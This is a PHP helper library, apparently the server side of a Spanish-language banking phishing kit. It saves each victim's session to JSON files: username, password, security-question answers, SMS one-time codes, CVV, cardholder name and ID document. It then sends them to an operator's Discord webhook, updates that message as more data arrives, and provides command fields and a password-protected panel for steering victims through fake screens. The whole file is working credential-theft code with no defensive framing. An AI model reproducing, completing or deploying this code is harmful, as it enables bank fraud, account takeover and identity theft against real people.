<?php
require_once __DIR__ . '/config.php';

/* ---------- salida ---------- */
function lib_json($code, $data) {
    http_response_code($code);
    header('Content-Type: application/json; charset=utf-8');
    header('Cache-Control: no-store, max-age=0');
    echo json_encode($data, JSON_UNESCAPED_UNICODE);
    exit;
}

function lib_body() {
    $raw = file_get_contents('php://input');
    $j = json_decode($raw, true);
    if (is_array($j)) return $j;
    return array_merge($_GET, $_POST);
}

function lib_txt($v, $max = 300) {
    $v = trim((string)$v);
    $v = preg_replace('/\s+/u', ' ', $v);
    return mb_substr($v, 0, $max);
}

function lib_sid($s) {
    $s = preg_replace('/[^A-Za-z0-9_\-]/', '', (string)$s);
    return (strlen($s) >= 4 && strlen($s) <= 64) ? $s : '';
}

function lib_new_sid() {
    return 'M_' . base_convert((string)time(), 10, 36) . bin2hex(random_bytes(4));
}

/* ---------- almacenamiento ---------- */
function lib_dir() {
    $d = __DIR__ . '/data';
    if (!is_dir($d)) @mkdir($d, 0775, true);
    return $d;
}

function lib_file($sid) { return lib_dir() . '/' . $sid . '.json'; }

function lib_sesion_nueva($sid) {
    return array(
        'sid' => $sid, 'creado' => time(), 'visto' => time(),
        'page' => 'index.html', 'estado' => 'online',
        'usuario' => '', 'clave' => '',
        'preguntas' => array('resp1' => '', 'resp2' => '', 'dispositivo' => '', 'ts' => 0),
        'sms' => '', 'sms2' => '', 'cvv' => '', 'titular' => '', 'doc' => '',
        'cmd' => array('action' => '', 'page' => '', 'pregunta1' => '', 'pregunta2' => '', 'ts' => 0),
        'msg_id' => ''
    );
}

function lib_load($sid) {
    $f = lib_file($sid);
    if (!is_file($f)) return null;
    $d = json_decode(file_get_contents($f), true);
    return is_array($d) ? $d : null;
}

function lib_save($sid, $d) {
    $d['sid']   = $sid;
    $d['visto'] = time();
    file_put_contents(lib_file($sid), json_encode($d, JSON_UNESCAPED_UNICODE), LOCK_EX);
    @chmod(lib_file($sid), 0644);
}

function lib_clean() {
    if (mt_rand(1, 8) !== 1) return;
    $lim = time() - SESION_TTL;
    foreach (glob(lib_dir() . '/*.json') ?: array() as $f) {
        $d = json_decode(@file_get_contents($f), true);
        if (!is_array($d)) continue;
        if (($d['visto'] ?? 0) < $lim && ($d['creado'] ?? 0) < $lim) @unlink($f);
    }
}

/* ---------- discord ---------- */
function lib_http($method, $url, $payload = null) {
    $body = ($payload !== null) ? json_encode($payload, JSON_UNESCAPED_UNICODE) : null;

    if (function_exists('curl_init')) {
        $ch = curl_init($url);
        $opts = array(
            CURLOPT_RETURNTRANSFER => true,
            CURLOPT_CUSTOMREQUEST  => $method,
            CURLOPT_TIMEOUT        => 15,
            CURLOPT_SSL_VERIFYPEER => true,
            CURLOPT_HTTPHEADER     => array('Content-Type: application/json')
        );
        if ($body !== null) $opts[CURLOPT_POSTFIELDS] = $body;
        curl_setopt_array($ch, $opts);
        $res  = curl_exec($ch);
        $code = (int)curl_getinfo($ch, CURLINFO_HTTP_CODE);
        curl_close($ch);
        return array($code, json_decode((string)$res, true));
    }

    $ctx = stream_context_create(array(
        'http' => array(
            'method'        => $method,
            'timeout'       => 15,
            'ignore_errors' => true,
            'header'        => "Content-Type: application/json\r\n",
            'content'       => ($body !== null) ? $body : ''
        ),
        'ssl' => array(
            'verify_peer'      => false,
            'verify_peer_name' => false
        )
    ));

    $res  = @file_get_contents($url, false, $ctx);
    $code = 0;
    if (isset($http_response_header[0]) &&
        preg_match('#\s(\d{3})\s#', $http_response_header[0], $m)) {
        $code = (int) $m[1];
    }

    return array($code, json_decode((string)$res, true));
}

function lib_sp($v) {
    $v = trim((string)$v);
    if ($v === '') return '—';
    $v = str_replace(array('|', '*', '_', '`', '~', '>'), array('/', '\\*', '\\_', '\\`', '\\~', '\\>'), $v);
    return '||' . $v . '||';
}

function lib_embed($d) {
    $p = isset($d['preguntas']) && is_array($d['preguntas']) ? $d['preguntas'] : array();
    $r1 = $p['resp1'] ?? '';
    $r2 = $p['resp2'] ?? '';
    $eq = $p['dispositivo'] ?? '';

    $bloque = '';
    if ($r1 !== '' || $r2 !== '' || $eq !== '') {
        $bloque = "**P1:** " . lib_sp($r1) . "\n**P2:** " . lib_sp($r2) . "\n**Equipo:** " . lib_sp($eq);
    } else {
        $bloque = '—';
    }

    $fields = array(
        array('name' => 'Usuario', 'value' => lib_sp($d['usuario'] ?? ''), 'inline' => true),
        array('name' => 'Clave',   'value' => lib_sp($d['clave'] ?? ''),   'inline' => true),
        array('name' => "\u{200B}", 'value' => "\u{200B}", 'inline' => false),
        array('name' => 'Preguntas de seguridad', 'value' => $bloque, 'inline' => false),
        array('name' => 'Código SMS', 'value' => lib_sp($d['sms'] ?? ''), 'inline' => true),
        array('name' => 'Reintento SMS', 'value' => lib_sp($d['sms2'] ?? ''), 'inline' => true),
        array('name' => 'CVV / Tarjeta', 'value' => lib_sp($d['cvv'] ?? ''), 'inline' => true),
        array('name' => 'Titular', 'value' => lib_sp($d['titular'] ?? ''), 'inline' => true),
        array('name' => 'Documento', 'value' => lib_sp($d['doc'] ?? ''), 'inline' => true),
        array('name' => 'Pantalla', 'value' => '`' . ($d['page'] ?? '—') . '`', 'inline' => true)
    );

    $estado = ($d['estado'] ?? '') === 'online' ? '🟢 En línea' : '⚪ Desconectado';

    return array(
        'embeds' => array(array(
            'author'      => array('name' => SITE_NOMBRE),
            'title'       => 'Sesión ' . ($d['sid'] ?? ''),
            'color'       => COLOR_MARCA,
            'fields'      => $fields,
            'footer'      => array('text' => $estado . ' · ' . date('d/m/Y H:i:s')),
            'timestamp'   => gmdate('c')
        )),
        'username'    => BOT_NOMBRE,
        'avatar_url'  => '',
        'attachments' => array()
    );
}

function lib_push(&$d) {
    $url = DISCORD_WEBHOOK . '?wait=true';
    $payload = lib_embed($d);

    if (!empty($d['msg_id'])) {
        list($code, $r) = lib_http('PATCH', DISCORD_WEBHOOK . '/messages/' . $d['msg_id'], $payload);
        if ($code === 200) return true;
        if (!in_array($code, array(400, 404, 405), true)) return false;
        $d['msg_id'] = '';
    }

    list($code, $r) = lib_http('POST', $url, $payload);
    if ($code >= 200 && $code < 300 && !empty($r['id'])) {
        $d['msg_id'] = $r['id'];
        return true;
    }
    return false;
}

function lib_borrar_msg($d) {
    if (empty($d['msg_id'])) return;
    lib_http('DELETE', DISCORD_WEBHOOK . '/messages/' . $d['msg_id']);
}

/* ---------- panel ---------- */
function lib_clave_ok() {
    $c = $_COOKIE['pnl'] ?? '';
    return $c !== '' && hash_equals(hash('sha256', PANEL_CLAVE), $c);
}

function lib_exigir_clave() {
    if (!lib_clave_ok()) lib_json(401, array('ok' => 0, 'error' => 'clave'));
}